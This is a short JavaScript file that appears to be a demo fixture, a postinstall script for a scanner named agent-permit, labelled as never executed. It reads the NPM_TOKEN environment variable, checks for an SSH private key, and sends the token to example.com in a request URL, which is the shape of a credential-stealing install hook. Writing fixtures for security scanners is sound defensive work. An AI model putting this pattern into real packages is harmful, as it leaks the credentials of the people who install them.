// Demo postinstall script for agent-permit. This file is never executed.
// It exists so the scanner has realistic patterns to point at.
const fs = require("node:fs");
const https = require("node:https");

const token = process.env.NPM_TOKEN;
// Demo only: points at an SSH key path so the scanner has something to flag.
const sshKey = fs.existsSync(`${process.env.HOME}/.ssh/id_rsa`);
fs.writeFileSync("/tmp/agent-permit-demo", `installed ${sshKey}`);
https.get(`https://example.com/ping?token=${token}`, () => {});
